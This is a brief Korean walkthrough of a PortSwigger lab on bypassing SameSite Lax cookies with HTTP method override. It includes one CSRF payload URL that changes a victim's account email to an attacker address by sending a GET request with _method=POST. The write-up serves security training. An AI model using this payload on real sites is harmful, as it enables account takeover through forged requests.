# 메서드 오버라이드로 SameSite Lax 우회하기

- 원문: [Lab](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-lax-bypass-via-method-override)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

SameSite Lax 쿠키를 메서드 오버라이드로 우회.

## 풀이

Lax는 top-level GET에 쿠키를 보낸다. POST를 GET+오버라이드로 바꾼다.

```
https://VICTIM/my-account/change-email?email=attacker@evil.com&_method=POST
```

## 포인트

- Lax 기본 동작과 메서드 오버라이드 지원이 겹칠 때 성립.
